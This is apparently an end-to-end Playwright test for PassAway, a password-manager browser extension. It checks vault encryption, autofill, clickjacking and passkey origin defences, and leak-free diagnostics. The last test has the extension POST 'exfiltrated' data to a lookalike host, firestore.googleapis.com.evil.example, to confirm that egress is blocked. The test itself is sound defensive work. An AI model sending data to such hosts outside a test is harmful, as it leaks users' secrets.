// End-to-end test of the built extension (dist/) in Playwright's Chromium.
//   npm run build && node test/e2e.mjs
// Set PASSAWAY_E2E_HEADFUL=1 to watch it.

import { chromium } from "playwright-core";
import http from "node:http";
import { readFile, mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import assert from "node:assert/strict";

const root = path.resolve(import.meta.dirname, "..");
const extensionDir = path.join(root, "dist");
const pagesDir = path.join(root, "test", "pages");
const PORT = 8757;
const MASTER = "e2e marble canyon 4471";

const server = http.createServer(async (req, res) => {
  const file = path.join(pagesDir, path.basename(new URL(req.url, "http://x").pathname));
  let body;
  try {
    body = await readFile(file);
  } catch {
    res.writeHead(404).end();
    return;
  }
  res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" }).end(body);
});
await new Promise((resolve) => server.listen(PORT, "127.0.0.1", resolve));

const userDataDir = await mkdtemp(path.join(tmpdir(), "passaway-e2e-"));
const context = await chromium.launchPersistentContext(userDataDir, {
  channel: "chromium",
  headless: !process.env.PASSAWAY_E2E_HEADFUL,
  args: [`--disable-extensions-except=${extensionDir}`, `--load-extension=${extensionDir}`],
});

const results = [];
async function step(name, fn) {
  const started = Date.now();
  try {
    await fn();
    results.push(`  ✓ ${name} (${Date.now() - started} ms)`);
  } catch (error) {
    results.push(`  ✗ ${name}: ${error.message}`);
    throw error;
  }
}

try {
  let [worker] = context.serviceWorkers();
  worker ??= await context.waitForEvent("serviceworker");
  const extensionId = new URL(worker.url()).host;
  const popupUrl = `chrome-extension://${extensionId}/popup.html`;
  const popup = await context.newPage();

  await step("create vault in the popup", async () => {
    await popup.goto(popupUrl);
    await popup.getByPlaceholder("Master password (12+ characters)").fill(MASTER);
    await popup.getByPlaceholder("Confirm master password").fill(MASTER);
    await popup.getByRole("button", { name: "Create vault" }).click();
    await popup.getByText("Recovery kit").waitFor({ timeout: 60_000 });
    assert.equal(await popup.locator("ol.words li").count(), 12);
    await popup.getByRole("checkbox").check();
    await popup.getByRole("button", { name: "Continue" }).click();
    await popup.getByText("Your vault is empty.").waitFor();
  });

  await step("add a login", async () => {
    await popup.getByRole("button", { name: "+ Add login" }).click();
    await popup.getByPlaceholder("Title").fill("Local test site");
    await popup.getByPlaceholder("Username or email").fill("alice");
    await popup.getByPlaceholder("Password").fill("s3cret-pass-123");
    await popup.getByPlaceholder("https://example.com").fill(`http://localhost:${PORT}`);
    await popup.getByRole("button", { name: "Save" }).click();
    await popup.getByRole("heading", { name: "Local test site" }).waitFor();
  });

  await step("vault storage holds no plaintext", async () => {
    const stored = await worker.evaluate(() => chrome.storage.local.get(null));
    const dump = JSON.stringify(stored);
    assert.ok(!dump.includes("s3cret-pass-123") && !dump.includes("Local test site"), "plaintext found in chrome.storage.local");
    const session = await worker.evaluate(() => chrome.storage.session.get(null));
    assert.ok(Array.isArray(session["vault.key"]), "unlocked key lives in session storage");
  });

  async function openDropdownAndClickFirst(page) {
    const username = page.locator("#username");
    await username.click();
    const box = await username.boundingBox();
    // PassAway's icon sits inside the field's right edge (closed shadow root).
    await page.waitForTimeout(700);
    await page.mouse.click(box.x + box.width - 17, box.y + box.height / 2);
    await page.waitForTimeout(900);
    await page.mouse.click(box.x + 40, box.y + box.height + 4 + 22);
    await page.waitForTimeout(700);
  }

  await step("inline autofill fills username and password after a real click", async () => {
    const page = await context.newPage();
    await page.goto(`http://localhost:${PORT}/login.html`);
    await openDropdownAndClickFirst(page);
    assert.equal(await page.locator("#username").inputValue(), "alice");
    assert.equal(await page.locator("#password").inputValue(), "s3cret-pass-123");
    await page.close();
  });

  await step("clickjacking overlay blocks inline autofill", async () => {
    const page = await context.newPage();
    await page.goto(`http://localhost:${PORT}/login.html?attack=overlay`);
    await openDropdownAndClickFirst(page);
    assert.equal(await page.locator("#password").inputValue(), "", "password must not be filled under an overlay");
    await page.close();
  });

  await step("logins are never offered to a different site", async () => {
    const page = await context.newPage();
    await page.goto(`http://127.0.0.1:${PORT}/login.html`);
    const reply = await worker.evaluate(async (url) => {
      const vaultList = await chrome.storage.local.get("vault.meta");
      return { url, hasMeta: !!vaultList["vault.meta"] };
    }, page.url());
    assert.ok(reply.hasMeta);
    await openDropdownAndClickFirst(page);
    assert.equal(await page.locator("#password").inputValue(), "");
    await page.close();
  });

  const rp = await context.newPage();
  await step("passkey registration through PassAway", async () => {
    await rp.goto(`http://localhost:${PORT}/webauthn.html`);
    const approval = context.waitForEvent("page", { predicate: (p) => p.url().includes("popup.html#passkey="), timeout: 15_000 });
    await rp.click("#register");
    const window = await approval;
    await window.getByRole("button", { name: "Save passkey in PassAway" }).click();
    await rp.waitForFunction(() => document.body.dataset.register !== "pending", null, { timeout: 15_000 });
    assert.equal(await rp.evaluate(() => document.body.dataset.register), "ok", await rp.locator("#log").textContent());
  });

  await step("passkey login verifies the signature at the relying party", async () => {
    const approval = context.waitForEvent("page", { predicate: (p) => p.url().includes("popup.html#passkey="), timeout: 15_000 });
    await rp.click("#login");
    const window = await approval;
    await window.getByText("alice@example.com").click();
    await rp.waitForFunction(() => document.body.dataset.login !== "pending", null, { timeout: 15_000 });
    assert.equal(await rp.evaluate(() => document.body.dataset.login), "ok", await rp.locator("#log").textContent());
  });

  await step("passkey request for another site's rp_id never reaches PassAway", async () => {
    const page = await context.newPage();
    await page.goto(`http://localhost:${PORT}/webauthn.html?rp=example.com`);
    let opened = false;
    const onPage = (p) => p.url().includes("popup.html#passkey=") && (opened = true);
    context.on("page", onPage);
    await page.click("#register");
    await page.waitForTimeout(3000);
    context.off("page", onPage);
    assert.equal(opened, false, "PassAway must not offer to create a passkey for a mismatched rp_id");
    await page.close();
  });

  await step("user verification required by a site needs the master password (UV flag checked by the RP)", async () => {
    const page = await context.newPage();
    await page.goto(`http://localhost:${PORT}/webauthn.html?uv=required`);
    const approval = context.waitForEvent("page", { predicate: (p) => p.url().includes("popup.html#passkey="), timeout: 15_000 });
    await page.click("#register");
    const window = await approval;
    const password = window.getByPlaceholder("Master password (required by this site)");
    await password.fill("not the master password");
    await window.getByRole("button", { name: "Save passkey in PassAway" }).click();
    await window.getByText("wrong master password").waitFor();
    await password.fill(MASTER);
    await window.getByRole("button", { name: "Save passkey in PassAway" }).click();
    await page.waitForFunction(() => document.body.dataset.register !== "pending", null, { timeout: 30_000 });
    assert.equal(await page.evaluate(() => document.body.dataset.register), "ok", await page.locator("#log").textContent());
    await page.close();
  });

  await step("pages can't open passkey prompts without a user gesture", async () => {
    const page = await context.newPage();
    let opened = false;
    const onPage = (p) => p.url().includes("popup.html#passkey=") && (opened = true);
    context.on("page", onPage);
    await page.goto(`http://localhost:${PORT}/webauthn.html?auto=1`);
    await page.waitForTimeout(3000);
    context.off("page", onPage);
    assert.equal(opened, false);
    await page.close();
  });

  await step("lock clears the session key", async () => {
    await popup.goto(popupUrl);
    await popup.getByRole("button", { name: "Lock" }).click();
    await popup.getByPlaceholder("Master password").waitFor();
    const session = await worker.evaluate(() => chrome.storage.session.get(null));
    assert.equal(session["vault.key"], undefined);
    await popup.getByPlaceholder("Master password").fill(MASTER);
    await popup.getByRole("button", { name: "Unlock" }).click();
    await popup.getByText("Local test site").first().waitFor({ timeout: 60_000 });
  });

  await step("diagnostic report has counts but no vault contents", async () => {
    await popup.getByRole("button", { name: "⚙" }).click();
    await popup.getByRole("button", { name: "Show diagnostic report" }).click();
    const report = await popup.locator("pre").textContent({ timeout: 15_000 });
    assert.match(report, /items: 1 logins, 0 notes, 0 cards, 2 passkeys, 0 unreadable/);
    for (const secret of ["alice", "s3cret-pass-123", "Local test site", MASTER, `localhost:${PORT}`]) {
      assert.ok(!report.includes(secret), `diagnostic report leaks "${secret}"`);
    }
  });

  await step("extension can't send data to hosts outside its allowlist", async () => {
    const attempt = (url) =>
      worker.evaluate(async (target) => {
        try {
          await fetch(target, { method: "POST", body: "exfiltrated", mode: "no-cors" });
          return "sent";
        } catch {
          return "blocked";
        }
      }, url);
    // Control: the local emulator range is allowed, so a block below is the policy, not the network.
    assert.equal(await attempt(`http://127.0.0.1:${PORT}/login.html`), "sent");
    assert.equal(await attempt("https://example.com/collect"), "blocked");
    assert.equal(await attempt("https://firestore.googleapis.com.evil.example/v1"), "blocked");
  });

  console.log(`\nExtension E2E passed:\n${results.join("\n")}`);
} catch (error) {
  console.log(`\nExtension E2E FAILED:\n${results.join("\n")}\n`);
  console.error(error);
  process.exitCode = 1;
} finally {
  await context.close();
  server.close();
  await rm(userDataDir, { recursive: true, force: true }).catch(() => undefined);
}
